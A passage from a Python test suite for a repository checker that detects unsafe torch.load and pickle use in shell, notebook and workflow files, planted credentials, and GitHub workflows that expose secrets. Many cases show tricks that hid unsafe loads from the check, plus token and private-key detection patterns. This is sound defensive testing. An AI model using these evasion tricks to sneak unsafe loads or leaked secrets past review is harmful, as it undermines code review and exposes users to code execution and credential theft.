                 planted('python3 -c "import torch; "$T".lo', 'ad(p)"'): [load.format(1)],
                 planted("python3 -c 'import pi", "c'\"${X}\"'kle'"):
                 ["x.sh:1: an import split by shell quoting or expansion, which this check cannot read"],
                 planted('python3 -c "import os, pi', 'c${X}kle"'):
                 ["x.sh:1: an import split by shell quoting or expansion, which this check cannot read"],
                 planted('python3 -c "from pi', 'c${X}kle import loads"'):
                 ["x.sh:1: an import split by shell quoting or expansion, which this check cannot read"],
                 "echo the copies from `ls raw`, fetched": [],
                 planted('python3 -c "import torch; torch.lo', 'ad(p, weights_only=True)"; echo "$HOME"'): [],
                 'python3 -c "import json; print($X)"': []}
        for text, expected in cases.items():
            with self.subTest(text):
                self.assertEqual(unsafe_loading_in_shell("x.sh", text), expected)

    def test_an_expansion_inside_a_shell_call_makes_it_unreadable(self):
        # Break test of 6a9df8e, H15: with X a newline and "); f(", bash 5.2.21 hands python3 torch.load(p, #\n); f(
        # weights_only=True) for the call below (seen), but the check read #$X as a Python comment, so it passed.
        unread = "x.sh:3: a torch.load call this check cannot read"
        for expansion in ("$X", "${X}", "`echo x`", "$(echo x)"):
            with self.subTest(expansion):
                text = planted('X="\n); f("\npython3 -c "import torch; torch.lo', f"ad(p, #{expansion}\n",
                               'weights_only=True)"')
                self.assertEqual(unsafe_loading_in_shell("x.sh", text), [unread])
        text = planted('X="\n); f("\npython3 -c "import torch; torch.lo', 'ad(p, #\nweights_only=True)"; echo $X')
        self.assertEqual(unsafe_loading_in_shell("x.sh", text), [])

    def test_an_ansi_c_quoted_string_with_an_escape_is_a_problem(self):
        # Break test of 6a9df8e, H8: bash 5.2.21 hands python3 torch.load(p) for torch.lo\x61d(p) in a $'...' string,
        # and import pickle for import pic\x6ble (seen), but no reading decoded the escapes, so these passed.
        escape = "x.sh:{}: a $'...' string with an escape, which this check cannot read"
        for body in ("import torch; torch.lo\\x61d(p)", "import torch; torch.lo\\141d(p)",
                     "import torch; torch.lo\\u0061d(p)", "import pic\\x6ble"):
            with self.subTest(body):
                self.assertEqual(unsafe_loading_in_shell("x.sh", planted("python3 -c $", f"'{body}'")), [escape.format(1)])
        self.assertEqual(unsafe_loading_in_shell("x.sh", planted("echo hi\nIFS=$", "'\\n' read -r x")), [escape.format(2)])
        self.assertEqual(unsafe_loading_in_shell("x.sh", planted("python3 -c $", "'import json'; echo 'a\\x61'")), [])

    def test_a_split_name_beside_a_whole_one_in_a_heredoc_body_bash_changes_is_a_problem(self):
        # Break test of 6a9df8e, H1: a body that bash changes (here \$ becomes $) was read twice, as written and as bash
        # hands it on, and the whole name on row 2 was counted once in each, so the two cancelled the split name beside
        # it. That holds for a << that is not a heredoc too. bash 5.2.21 hands python3 torch.load(b) from both (seen).
        line = planted('python3 -c "import torch; torch.lo', 'ad(a, weights_only=True); torch.lo"\'', "ad(b)'\n")
        for text in ("bash <<SH\n" + line + "echo \\$HOME\nSH\n", "echo '<<EOF'\n" + line + "echo \\$HOME\nEOF\n"):
            with self.subTest(text):
                self.assertEqual(unsafe_loading_in_shell("x.sh", text),
                                 ["x.sh:2: torch.load split by shell quoting or expansion, which this check cannot read"])

    def test_a_markdown_line_a_test_runs_through_bash_is_read(self):
        # Break test of 1da422d, H19: test_bench_v2_review.py runs RESCORE.md's git add -f line with bash -c, and a load
        # added to that line gave no problem, though the same line in a .sh file gave 1.
        with tempfile.TemporaryDirectory() as tmp:
            doc = Path(tmp) / "model" / "RESCORE.md"
            doc.parent.mkdir()
            doc.write_text("# Notes\n\n" + planted("    git add -f out; python3 -c 'import torch; torch.lo", "ad(p)'\n"),
                           encoding="utf-8")
            self.assertEqual(loading_problems([doc], Path(tmp)),
                             ["model/RESCORE.md:3: torch.load without weights_only=True"])

    def test_a_module_that_holds_a_loader_used_as_a_value_or_imported_by_name_is_found(self):
        # Break test of 1da422d, H12: only imports were followed, so a load through a module bound by assignment, a
        # parameter, a container, getattr, importlib, __import__ or sys.modules gave no problem.
        cases = {"import torch\nt = torch\nt.load(p)": 1, "import torch\ns = torch.serialization\ns.load(p)": 1,
                 "import torch\ndef f(m):\n    return m.load(p)\nf(torch)": 1,
                 "import torch\nmods = {'t': torch}\nmods['t'].load(p)": 1, "import torch\ngetattr(torch, 'load')(p)": 2,
                 "from torch import serialization\nx = serialization": 1, "import numpy as np\nxp = np": 1,
                 "import torch, sentencepiece as spm\nok = torch and spm": 1,
                 "import importlib\nimportlib.import_module('torch').load(p)": 1, "__import__('torch').load(p)": 1,
                 "import sys, torch\nsys.modules['torch'].load(p)": 1, "pickle = __import__('pickle')\npickle.load(f)": 1,
                 "import importlib\nimportlib.import_module('pickle').load(f)": 1,
                 "import torch\nok = torch is not None\nx = torch.zeros(1)\ny = x.numpy()": 0,
                 "import importlib\nos = importlib.import_module('os')\nh = __import__('hashlib')": 0}
        for src, n in cases.items():
            with self.subTest(src):
                self.assertEqual(len(unsafe_loading("planted", src)), n)
        self.assertEqual(unsafe_loading("planted", "import torch\nt = torch"),
                         ["planted:2: torch used as a value, so a load through it goes unread"])
        self.assertEqual(unsafe_loading("planted", "x = __import__('torch')"),
                         ["planted:1: imports torch dynamically, so a load through it goes unread"])

    def test_a_cell_magic_body_is_read_as_ipython_runs_it(self):
        # Break test of 1da422d, H17: IPython 9.0.0 hands a %%capture, %%time or %%timeit body to transform_cell, whose
        # static transformations "deal with things like ``%magic`` and ``!system`` commands" (E-10, E-16), so its !
        # lines run as shell and the rest as Python. With a ! line the body did not parse and was dropped unread.
        with tempfile.TemporaryDirectory() as tmp:
            notebook = Path(tmp) / "n.ipynb"
            for magic in ("%%capture", "%%time", "%%timeit -n 1"):
                with self.subTest(magic):
                    write_notebook(notebook, f"{magic}\nimport torch as t\n!echo hi\n" + planted("m = t.lo", "ad(p)"))
                    self.assertEqual(loading_problems([notebook], Path(tmp)),
                                     ["n.ipynb cell 0:4: torch.load without weights_only=True"])
                    write_notebook(notebook, "import torch as t", f"{magic}\n!echo hi\n" + planted("m = t.lo", "ad(p)"))
                    self.assertEqual(loading_problems([notebook], Path(tmp)),
                                     ["n.ipynb cell 1:3: torch.load without weights_only=True"])
            for body, n in {"%%writefile x.py\n!echo hi": 1, "%%html\n" + planted("<b>t.lo", "ad(p)</b>"): 1,
                            "%%writefile notes.txt\nhello": 0}.items():
                with self.subTest(body):
                    write_notebook(notebook, body)
                    magic = body.split()[0]
                    self.assertEqual(loading_problems([notebook], Path(tmp)),
                                     [f"n.ipynb cell 0: a {magic} cell with a loader call or a ! line in its body, "
                                      "which this check cannot follow"] * n)

    def test_a_line_magic_statement_and_a_timeit_setup_line_are_read_as_python(self):
        # Break test of 6a9df8e, H5: IPython runs the statement of a %time, %timeit or %prun line, and a %%timeit
        # line's rest after its options, as Python in the notebook's namespace (the external facts of the break test
        # of 6a9df8e, E-09, E-10), but these were read as shell text only, so an alias, a value or getattr there
        # passed; and a %%prun body that did not parse was dropped unread. IPython refuses %%timeit -s (E-11).
        load = "torch.load without weights_only=True"
        cases = {("import torch as t\np = 'c.pt'", "%time m = t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t\np = 'c.pt'", "%timeit -n1 t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t", "%prun -s cumulative -q t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t", "%time --no-raise-error m = t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t", "%time %timeit -r 1 t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t", "for q in [p]:\n    %time m = t.load(q)"): [f"n.ipynb cell 1:2: {load}"],
                 ("p = 'c.pt'", "%%timeit -n1 -r1 import torch as t\nm = t.load(p)"): [f"n.ipynb cell 1:2: {load}"],
                 ("import torch", "%time m = getattr(torch, 'load')(p)"):
                 ["n.ipynb cell 1:1: torch.load used other than in a call, so weights_only goes unread",
                  "n.ipynb cell 1:1: torch used as a value, so a load through it goes unread"],
                 ("import torch as t", "%%prun\nf = t.load\n%time x = 1\nf('c.pt')"):
                 ["n.ipynb cell 1: a %%prun cell whose body does not parse as Python, which this check cannot follow"],
                 ("import torch as t", "%%timeit -n1 -s import torch as t\nm = 1"):
                 ["n.ipynb cell 1: a %%timeit line whose options or statement this check cannot read"],
                 ("import torch as t", "%timeit -n1 m = t.load(p"):
                 ["n.ipynb cell 1: a %timeit line whose options or statement this check cannot read"],
                 ("import torch as t", "%time m = t.load(p, weights_only=True)\n%timeit -n1 -r1 x = 1"): [],
                 ("import torch as t", "%%timeit -n1 -r1 pass\n%time !ls\nx = 1"): []}
        with tempfile.TemporaryDirectory() as tmp:
            notebook = Path(tmp) / "n.ipynb"
            for cells, expected in cases.items():
                with self.subTest(cells[1]):
                    write_notebook(notebook, *cells)
                    self.assertEqual(loading_problems([notebook], Path(tmp)), expected)

    def test_a_shell_or_magic_line_continued_with_a_backslash_is_read_joined(self):
        # Break test of 6a9df8e, H9: IPython 9.0.0 joins a ! or % line that ends in a backslash with the next line,
        # with one space (the external facts of the break test of 6a9df8e, E-12), but the next line was read as
        # Python, so a load that sh and bash run there passed (seen with a stand-in python3).
        load = "torch.load without weights_only=True"
        cases = {(planted("!echo hi \\\nx=1#;python3 -c \"import torch; torch.lo", "ad('c.pt')\""),):
                 [f"n.ipynb cell 0:1: {load}"],
                 ("import torch as t", "%time m = \\\n    t.load(p)"): [f"n.ipynb cell 1:1: {load}"],
                 ("import torch as t", "!echo a \\ \nm = t.load(p)"): [f"n.ipynb cell 1:2: {load}"],
                 ("!python3 train.py \\\n    --resume c.pt \\\n    --steps 1",): []}
        with tempfile.TemporaryDirectory() as tmp:
            notebook = Path(tmp) / "n.ipynb"
            for cells, expected in cases.items():
                with self.subTest(cells[-1]):
                    write_notebook(notebook, *cells)
                    self.assertEqual(loading_problems([notebook], Path(tmp)), expected)

    def test_a_script_without_a_suffix_is_read_by_its_shebang(self):
        # Break test of 6a9df8e, H19: shell and Python scripts were found by their suffix only, so a tracked
        # executable script without one passed whatever it loaded.
        scripts = {"rescore": planted("#!/usr/bin/env bash\nset -e\npython3 -c 'import torch; torch.lo", "ad(p)'\n"),
                   "tool": planted("#!/usr/bin/env python3\nimport pic", "kle\n"),
                   "run": planted("#!/bin/sh\npython3 -c 'import torch; torch.lo", "ad(p)'\n"),
                   "notes": planted("python3 -c 'import torch; torch.lo", "ad(p)'\n"),
                   "node": planted("#!/usr/bin/env node\nconsole.log('torch.lo", "ad(p)')\n")}
        with tempfile.TemporaryDirectory() as tmp:
            for name, text in scripts.items():
                (Path(tmp) / name).write_text(text, encoding="utf-8")
            self.assertEqual(loading_problems([Path(tmp) / name for name in scripts], Path(tmp)),
                             ["tool:2: imports pickle, which can run code from the file it loads",
                              "rescore:3: torch.load without weights_only=True",
                              "run:2: torch.load without weights_only=True"])

    def test_a_carriage_return_in_shell_text_is_read_as_bash_reads_it(self):
        # Break test of 6a9df8e, H6: the file was read with universal newlines, so the line "pass\r" ended the heredoc
        # for the check, while bash 5.2.21 compares the line as it is and hands python3 the load after it (seen).
        with tempfile.TemporaryDirectory() as tmp:
            script = Path(tmp) / "x.sh"
            for end, expected in {"pass\r\n": ["x.sh:4: torch.load without weights_only=True"], "pass\n": []}.items():
                with self.subTest(end):
                    script.write_bytes(planted("python3 - <<'pass'\nimport torch as t\n", end, "m = t.lo",
                                               "ad(p)\npass\n").encode())
                    self.assertEqual(loading_problems([script], Path(tmp)), expected)

    def test_a_comment_or_a_string_in_shell_text_is_not_an_argument(self):
        # Codex's review of b7a3577: a commented-out weights_only=True line passed for the call around it.
        cases = {planted("python - <<'PY'\nimport torch\nx = torch.lo",
                         'ad(\n    p,\n    # weights_only=True,\n    weights_only=False)\nPY'): 1,
                 planted('python3 -c "import torch\ntorch.lo', 'ad(p,  # weights_only=True\n  weights_only=False)"'): 1,
                 planted("python3 -c 'import torch; torch.lo", 'ad(p, "weights_only=True")\''): 1,
                 planted("python - <<'PY'\nimport torch as t\nt.lo", 'ad(p)\nPY'): 1,
                 planted("python3 -c 'import torch; torch .lo", "ad(p)'"): 1,
                 planted("cat <<'EOF' | bash\n'python3' '-c' 'import torch; torch.lo", "ad(p)'\nEOF"): 1,
                 # a call the tokenizer cannot read (here a shell-escaped quote) counts as unsafe
                 planted('python3 -c "import torch; torch.lo', 'ad(\\"c.pt\\", weights_only=True)"'): 1,
                 "python - <<'PY'\nimport torch\nx = torch.load(p,  # a checkpoint\n    weights_only=True)\nPY": 0,
                 "python - <<'PY'\nimport torch\nx = torch.load(\"a)b\", weights_only=True)\nPY": 0}
        for text, n in cases.items():
            with self.subTest(text):
                self.assertEqual(len(unsafe_loading_in_shell("x.sh", text)), n)

    def test_a_shell_call_the_check_cannot_read_is_reported_as_unreadable(self):
        # Break test of 1da422d, H22: a call the tokenizer could not read was reported as one without weights_only=True.
        unreadable = planted('python3 -c "import torch; torch.lo', 'ad(\\"c.pt\\", weights_only=True)"')
        self.assertEqual(unsafe_loading_in_shell("x.sh", unreadable), ["x.sh:1: a torch.load call this check cannot read"])
        self.assertEqual(unsafe_loading_in_shell("x.sh", planted("python3 -c 'import torch; torch.lo", "ad(p)'")),
                         ["x.sh:1: torch.load without weights_only=True"])

    def test_each_torch_load_in_shell_text_is_read_by_its_own_arguments(self):
        cases = {planted("python - <<'PY'\ntorch.lo", 'ad(a, weights_only=True); torch.lo', 'ad(b)\nPY'): 1,
                 planted("python - <<'PY'\ntorch.lo", 'ad(p, map_location=f(weights_only=True))\nPY'): 1,
                 planted("python - <<'PY'\ntorch.serialization.lo", 'ad(p)\nPY'): 1,
                 planted("python3 -c 'import os, pic", "kle'"): 1,
                 planted("python3 -c 'from di", 'll import lo', "ad'"): 1,
                 "python - <<'PY'\nx = torch.load(\n    p,\n    weights_only=True)\nPY": 0}
        for text, n in cases.items():
            with self.subTest(text):
                self.assertEqual(len(unsafe_loading_in_shell("x.sh", text)), n)

    def test_a_workflow_run_step_is_read_as_shell_text(self):
        with tempfile.TemporaryDirectory() as tmp:
            workflow = Path(tmp) / "w.yml"
            workflow.write_text(planted('jobs:\n  a:\n    steps:\n      - run: python -c "import torch; torch.lo',
                                        'ad(\'c.pt\')"\n'),
                                encoding="utf-8")
            self.assertEqual(len(loading_problems([workflow], Path(tmp))), 1)

    def test_a_yaml_escape_in_a_run_step_is_a_problem(self):
        # Break test of 1da422d, H18: YAML decodes torch.lo\x61d, or an escaped line break, before the shell runs it.
        head = "jobs:\n  a:\n    runs-on: x\n    steps:\n"
        with tempfile.TemporaryDirectory() as tmp:
            for run in ("\"python -c 'import torch; torch.lo\\x61d(p)'\"\n",
                        "\"python -c 'import torch; torch.lo\\\n          ad(p)'\"\n"):
                with self.subTest(run):
                    (Path(tmp) / "w.yml").write_text(head + "      - run: " + run, encoding="utf-8")
                    self.assertEqual(loading_problems([Path(tmp) / "w.yml"], Path(tmp)),
                                     ["w.yml:5: YAML this check cannot read (an escape in a double-quoted string)"])

    def test_each_kind_of_shell_file_and_a_tab_stripped_heredoc_are_read(self):
        # Break test of 1da422d, H20: no planted .sh, .bash or .yaml file went through loading_problems, and no
        # <<- heredoc was planted.
        load = planted("python - <<'PY'\nimport torch as t\nt.lo", 'ad(p)\nPY\n')
        with tempfile.TemporaryDirectory() as tmp:
            for suffix, text in ((".sh", load), (".bash", load),
                                 (".yaml", planted("run: python -c 'import torch; torch.lo", "ad(p)'\n"))):
                with self.subTest(suffix):
                    (Path(tmp) / f"x{suffix}").write_text(text, encoding="utf-8")
                    self.assertEqual(len(loading_problems([Path(tmp) / f"x{suffix}"], Path(tmp))), 1)
        self.assertEqual(unsafe_loading_in_shell("x.sh", planted("python - <<-PY\n\timport torch as t\n\tt.lo",
                                                                 "ad(p)\n\tPY\n")),
                         ["x.sh:3: torch.load without weights_only=True"])


class CredentialTests(unittest.TestCase):
    def test_no_tracked_file_holds_a_credential(self):
        files = tracked_files()
        self.assertIn(HERE / "tools.py", files)
        found = [p for f in files for p in credentials(f.relative_to(ROOT).as_posix(), file_text(f))]
        self.assertEqual(found, [])
        self.assertEqual([f.relative_to(ROOT).as_posix() for f in files if credential_file(f)], [])

    def test_notebooks_keep_no_outputs(self):
        notebooks = [f for f in tracked_files() if f.suffix == ".ipynb"]
        self.assertTrue(notebooks)
        self.assertEqual([p for f in notebooks for p in notebook_outputs(f.name, f.read_text(encoding="utf-8"))], [])

    def test_the_scan_finds_each_kind(self):
        text = "\n".join([planted("gh", "p_", "A1" * 18), planted("github", "_pat_", "B2" * 20),
                          planted("h", "f_", "C3" * 17), planted("token_id = \"a", "k-", "D4" * 11),
                          planted("a", "s-", "E5" * 11), planted("-----BEGIN OPENSSH ", "PRIVATE KEY-----")])
        self.assertEqual([p.split(": ", 1)[1] for p in credentials("planted", text)],
                         ["GitHub token", "GitHub token", "Hugging Face token", "Modal token", "Modal token",
                          "private key"])
        self.assertEqual(credentials("planted", "hf_transfer task-based ghp_short as-a-service"), [])
        self.assertTrue(credential_file(Path("model/.modal.toml")) and credential_file(Path("key.pem")))
        self.assertEqual(notebook_outputs("n", json.dumps({"cells": [
            {"cell_type": "code", "source": [], "outputs": [{"text": "Enter this code:"}]}]})), ["n cell 0: saved output"])

    def test_every_github_token_prefix_and_an_unnamed_private_key_are_found(self):
        # Break test of 1da422d, H20: only ghp_, github_pat_ and an OPENSSH key were planted.
        text = "\n".join([planted("gh", c, "_", "F6" * 18) for c in "ousr"] + [planted("-----BEGIN ", "PRIVATE KEY-----")])
        self.assertEqual([p.split(": ", 1)[1] for p in credentials("planted", text)], ["GitHub token"] * 4 + ["private key"])

    def test_a_pgp_or_putty_private_key_is_found(self):
        # Break test of 6a9df8e, H14: OpenPGP armors a private key as BEGIN PGP PRIVATE KEY BLOCK (PGP 2.x: SECRET),
        # and a PuTTY key file starts PuTTY-User-Key-File-<version>: (the external facts of the break test of
        # 6a9df8e, E-14, E-15, E-18), and neither was a private key to the scan.
        text = "\n".join([planted("-----BEGIN ", "PGP PRIVATE KEY BLOCK-----"), planted("-----BEGIN ", "PGP SECRET KEY BLOCK-----"),
                          planted("PuTTY-User-", "Key-File-3: ssh-ed25519"), planted("PuTTY-User-", "Key-File-2: ssh-rsa")])
        self.assertEqual(credentials("planted", text), [f"planted:{n}: private key" for n in range(1, 5)])
        public = "\n".join([planted("-----BEGIN ", "PGP PUBLIC KEY BLOCK-----"), "PuTTY key files hold a private key"])
        self.assertEqual(credentials("planted", public), [])

    def test_each_listed_credential_file_name_is_found(self):
        # Break test of 6a9df8e, H12: these names were in no planted case, so removing any one passed every test.
        names = [".env", ".git-credentials", ".netrc", "stored_tokens", "token"]
        self.assertEqual([n for n in names if not credential_file(Path("repo") / n)], [])
        self.assertFalse(credential_file(Path("repo") / "tokens.md"))

    def test_every_openssh_default_key_name_is_a_credential_file(self):
        # Break test of 1da422d, H23: only id_rsa, id_ecdsa and id_ed25519 were credential files. OpenSSH's ssh(1)
        # and ssh-keygen(1) name these as the default identity files (E-12, E-13), and id_dsa was one in OpenBSD 7.4
        # (E-19).
        names = ["id_mldsa44_ed25519", "id_mldsa87_p384", "id_ecdsa384_sk", "id_ecdsa_sk", "id_ecdsa", "id_ed25519_sk",
                 "id_ed25519", "id_rsa", "id_dsa"]
        self.assertEqual([n for n in names if not credential_file(Path(".ssh") / n)], [])

    def test_a_token_in_utf_16_or_32_or_right_after_an_underscore_is_found(self):
        # Break test of 1da422d, H23: a tracked file holding an HF token in UTF-16 passed the repository test, and \b
        # did not match a token right after _.
        line = planted("HF_TOKEN=h", "f_", "C3" * 17) + "\n"
        encoded = {"utf-8": line.encode("utf-8"), "utf-8 with a BOM": line.encode("utf-8-sig"),
                   "utf-16le": line.encode("utf-16"), "utf-16be": codecs.BOM_UTF16_BE + line.encode("utf-16-be"),
                   "utf-32le": line.encode("utf-32"), "utf-32be": codecs.BOM_UTF32_BE + line.encode("utf-32-be")}
        with tempfile.TemporaryDirectory() as tmp:
            for encoding, data in encoded.items():
                with self.subTest(encoding):
                    (Path(tmp) / "notes.txt").write_bytes(data)
                    self.assertEqual(credentials("notes.txt", file_text(Path(tmp) / "notes.txt")),
                                     ["notes.txt:1: Hugging Face token"])
        text = "\n".join([planted("_gh", "p_", "A1" * 18), planted("x_h", "f_", "C3" * 17),
                          planted("id_a", "k-", "D4" * 11)])
        with self.subTest("after _"):
            self.assertEqual(credentials("planted", text),
                             ["planted:1: GitHub token", "planted:2: Hugging Face token", "planted:3: Modal token"])


    def test_a_pem_name_in_any_case_and_utf_16_or_32_without_a_bom_are_found(self):
        # Break test of 6a9df8e, H21: KEY.PEM was not a credential file, and a token in UTF-16 or 32 with no byte
        # order mark was read as UTF-8 only, so its NUL bytes hid it.
        self.assertEqual([n for n in ("KEY.PEM", "key.Pem", "key.pem") if not credential_file(Path(n))], [])
        line = planted("HF_TOKEN=h", "f_", "C3" * 17) + "\n"
        with tempfile.TemporaryDirectory() as tmp:
            for encoding in ("utf-16-le", "utf-16-be", "utf-32-le", "utf-32-be", "utf-8"):
                with self.subTest(encoding):
                    (Path(tmp) / "notes.txt").write_bytes(line.encode(encoding))
                    found = credentials("notes.txt", file_text(Path(tmp) / "notes.txt"))
                    self.assertEqual([p.split(": ", 1)[1] for p in found], ["Hugging Face token"])
            (Path(tmp) / "image.bin").write_bytes(b"\x89PNG\0\0\0" + line.encode("utf-8") + b"\0\xff")
            self.assertEqual(credentials("image.bin", file_text(Path(tmp) / "image.bin")),
                             ["image.bin:1: Hugging Face token"])


class WorkflowTests(unittest.TestCase):
    def test_ci_gives_pull_requests_no_secret_and_no_write_token(self):
        self.assertTrue(sorted((ROOT / ".github" / "workflows").glob("*.y*ml")))
        self.assertEqual(ci_problems(ROOT), [])

    def test_a_local_action_a_workflow_runs_is_read_with_the_same_rules(self):
        # Break test of 1da422d, H7: a composite action's steps run in the workflow's job, but only the workflows
        # were read, so a checkout in .github/actions/fetch/action.yml kept the token on disk unseen.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        action = ("name: fetch\nruns:\n  using: composite\n  steps:\n    - uses: ./.github/actions/inner\n"
                  "    - run: echo fetched\n      shell: bash\n")
        inner = "runs:\n  using: composite\n  steps:\n    - uses: actions/checkout@v4\n"
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for path, text in ((".github/workflows/w.yml", self.workflow(steps=checkout + "      - uses: ./.github/actions/fetch\n"
                                                                         "      - uses: ./.github/actions/gone\n")),
                               (".github/actions/fetch/action.yml", action), (".github/actions/inner/action.yaml", inner)):
                (root / path).parent.mkdir(parents=True, exist_ok=True)
                (root / path).write_text(text, encoding="utf-8")
            self.assertEqual(ci_problems(root), [
                "w.yml: uses ./.github/actions/gone, a local action this check cannot find",
                ".github/actions/inner/action.yaml: a checkout step without persist-credentials: false keeps the token "
                "on disk"])

    def test_a_remote_reusable_workflow_and_a_checkout_under_a_path_are_problems(self):
        # Break test of 6a9df8e, H20: a reusable workflow in another repository runs as the caller's jobs with its
        # token (the external facts of the break test of 6a9df8e, E-06, E-07), but it gave no problem, and nor did
        # actions/checkout/.@v4 without persist-credentials: false.
        head = "on:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  call:\n"
        remote = "planted: uses a reusable workflow from another repository, whose steps this check cannot read"
        for value in ("other/repo/.github/workflows/w.yml@v1", "Other/Repo/.github/workflows/W.YAML@main"):
            with self.subTest(value):
                self.assertEqual(workflow_problems("planted", head + f"    uses: {value}\n"), [remote])
        keep = "planted: a checkout step without persist-credentials: false keeps the token on disk"
        for value in ("actions/checkout/.@v4", "Actions/Checkout/sub/dir@v4"):
            with self.subTest(value):
                self.assertEqual(workflow_problems("planted", self.workflow(steps=f"      - uses: {value}\n")), [keep])
                steps = f"      - uses: {value}\n        with:\n          persist-credentials: false\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])
        # GitHub documents $/path and $/.github/workflows/f same-repository references (E-01 of the break test of
        # 6a9df8e), which this check does not follow, so each stays a value it cannot read.
        unread = "a uses value this check cannot read"
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for text in (self.workflow(steps=checkout + "      - uses: $/.github/actions/x\n"),
                     head + "    uses: $/.github/workflows/f.yml\n"):
            with self.subTest(text):
                self.assertEqual(workflow_problems("planted", text), [f"planted: {unread}"])
                with tempfile.TemporaryDirectory() as tmp:
                    (Path(tmp) / ".github" / "workflows").mkdir(parents=True)
                    (Path(tmp) / ".github" / "workflows" / "w.yml").write_text(text, encoding="utf-8")
                    self.assertEqual(ci_problems(Path(tmp)), [f"w.yml: {unread}"])

    def test_the_check_finds_each_widening(self):
        bad = ("on:\n  pull_request_target:\njobs:\n  a:\n    permissions:\n      contents: write\n    steps:\n"
               "      - uses: actions/checkout@v4\n      - run: echo ${{ secrets.HF_TOKEN }}\n")
        self.assertEqual(len(workflow_problems("planted", bad)), 5)
        good = "permissions:\n  contents: read  # write would fail\n"
        self.assertEqual(workflow_problems("planted", good), [])

    def test_a_workflow_run_trigger_and_inherited_secrets_are_found(self):
        # Break test of 1da422d, H20: only pull_request_target and ${{ secrets.X }} were planted.
        text = self.workflow().replace("  pull_request:\n", "  workflow_run:\n    workflows: [x]\n")
        self.assertEqual(workflow_problems("planted", text),
                         ["planted: a pull_request_target or workflow_run trigger runs with the base repository's secrets"])
        text = ("on: pull_request\npermissions: {contents: read}\njobs:\n  a:\n    uses: ./.github/workflows/r.yml\n"
                "    secrets: inherit\n")
        self.assertEqual(workflow_problems("planted", text), ["planted: uses a secret"])

    def test_a_secret_anywhere_inside_an_expression_is_found(self):
        # Break test of 1da422d, H3: a } between ${{ and secrets hid the secret.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for expression in ("format('{0}', secrets.HF_TOKEN)", "join(fromJSON('[\"{}\"]'), secrets.HF_TOKEN)",
                           "format('}}', secrets.HF_TOKEN)", "format('{0}',\n            secrets.HF_TOKEN)"):
            with self.subTest(expression):
                steps = checkout + f"      - run: |\n          echo ${{{{ {expression} }}}}\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), ["planted: uses a secret"])
        steps = checkout + "      - run: echo ${{ github.sha }} has no secrets\n"
        self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_the_workflow_token_and_a_secret_in_any_case_are_secrets(self):
        # Break test of 1da422d, H8: github.token is "functionally equivalent to the GITHUB_TOKEN secret" (GitHub's
        # contexts reference, E-03) and secret names "Are case insensitive when referenced" (its secrets reference,
        # E-20). Whether the secrets context name is case-insensitive too is not established, so any case counts.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for expression in ("github.token", "github['token']", "GitHub.Token", "Secrets.HF_TOKEN", "SECRETS['HF_TOKEN']"):
            with self.subTest(expression):
                steps = checkout + f"      - run: gh pr view\n        env:\n          GH_TOKEN: ${{{{ {expression} }}}}\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), ["planted: uses a secret"])
        steps = checkout + "      - run: echo ${{ github.repository }} needs no token\n"
        self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_the_github_context_read_whole_is_a_secret(self):
        # Break test of 6a9df8e, H3: the whole github context "includes sensitive information such as github.token"
        # (the external facts of the break test of 6a9df8e, E-03), but only github.token and github['token'] were
        # looked for, so toJSON(github) passed.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for expression in ("toJson(github)", "toJSON(GitHub)", "join(github.*, ',')", "fromJSON(toJSON(github)).token",
                           "format('{0}', github )", "github"):
            with self.subTest(expression):
                steps = checkout + f"      - run: echo \"$C\"\n        env:\n          C: ${{{{ {expression} }}}}\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), ["planted: uses a secret"])
        for expression in ("github.event.pull_request.number", "github['sha']", "steps.github.outputs.x",
                           "inputs.github-token", "'github'", "github . sha"):
            with self.subTest(expression):
                steps = checkout + f"      - run: echo \"$C\"\n        env:\n          C: ${{{{ {expression} }}}}\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_a_secret_in_a_single_quoted_string_is_read_as_yaml_decodes_it(self):
        # Codex's review of 62ded94 (5079937539): YAML reads '' in a single-quoted string as one ' (Ruby's Psych 5.1.2
        # with libyaml 0.2.5 reads these values as ${{ github['token'] }} and ${{ format('}}', secrets.HF_TOKEN) }}),
        # but the check read the '' as written, so both passed.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        for value in ("'${{ github[''token''] }}'", "'${{ format(''}}'', secrets.HF_TOKEN) }}'"):
            with self.subTest(value):
                steps = checkout + f"      - run: gh pr view\n        env:\n          GH_TOKEN: {value}\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), ["planted: uses a secret"])
        steps = checkout + "      - run: 'echo ${{ github.sha }} isn''t a token'\n"
        self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [])

    def test_a_step_whose_shell_is_not_bash_or_sh_is_a_problem(self):
        # Break test of 6a9df8e, H2: GitHub runs shell: python as python {0} and a template as the command it names
        # (the external facts of the break test of 6a9df8e, E-01, E-02), but the run text was read as shell only, so a
        # Python torch.load in it passed.
        checkout = "      - uses: actions/checkout@v4\n        with:\n          persist-credentials: false\n"
        shell = "planted: a run step whose shell is not bash or sh, which this check does not read"
        for value in ("python", "Python", "python3 {0}", "'python'", "pwsh", "bash -e {0}", "Bash", "|"):
            with self.subTest(value):
                steps = checkout + f"      - shell: {value}\n        run: |\n          import torch\n"
                self.assertEqual(workflow_problems("planted", self.workflow(steps=steps)), [shell])
        defaults = self.workflow(job="    defaults:\n      run:\n        shell: python\n")
